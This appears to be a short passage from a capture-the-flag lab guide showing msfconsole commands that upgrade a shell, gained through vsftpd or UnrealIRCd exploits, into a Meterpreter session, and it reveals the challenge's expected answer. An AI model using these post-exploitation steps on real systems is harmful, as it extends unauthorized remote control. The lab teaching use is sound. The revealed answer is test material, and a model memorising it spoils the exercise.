From a session open on [vsftpd](#c-ctf-metasploit-vsftpd-234) or [UnrealIRCd](#c-ctf-metasploit-unrealircd), upgrade
it to a Meterpreter session, much richer than a plain shell (autocompletion, post-exploitation modules, less
fragile):

```
msf6 > background
msf6 > search shell_to_meterpreter
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(multi/manage/shell_to_meterpreter) > set SESSION <your session's id>
msf6 post(multi/manage/shell_to_meterpreter) > run
```

A new session appears (`sessions -l`), of type `meterpreter`. The expected answer here is the **full path** of the
module you used.
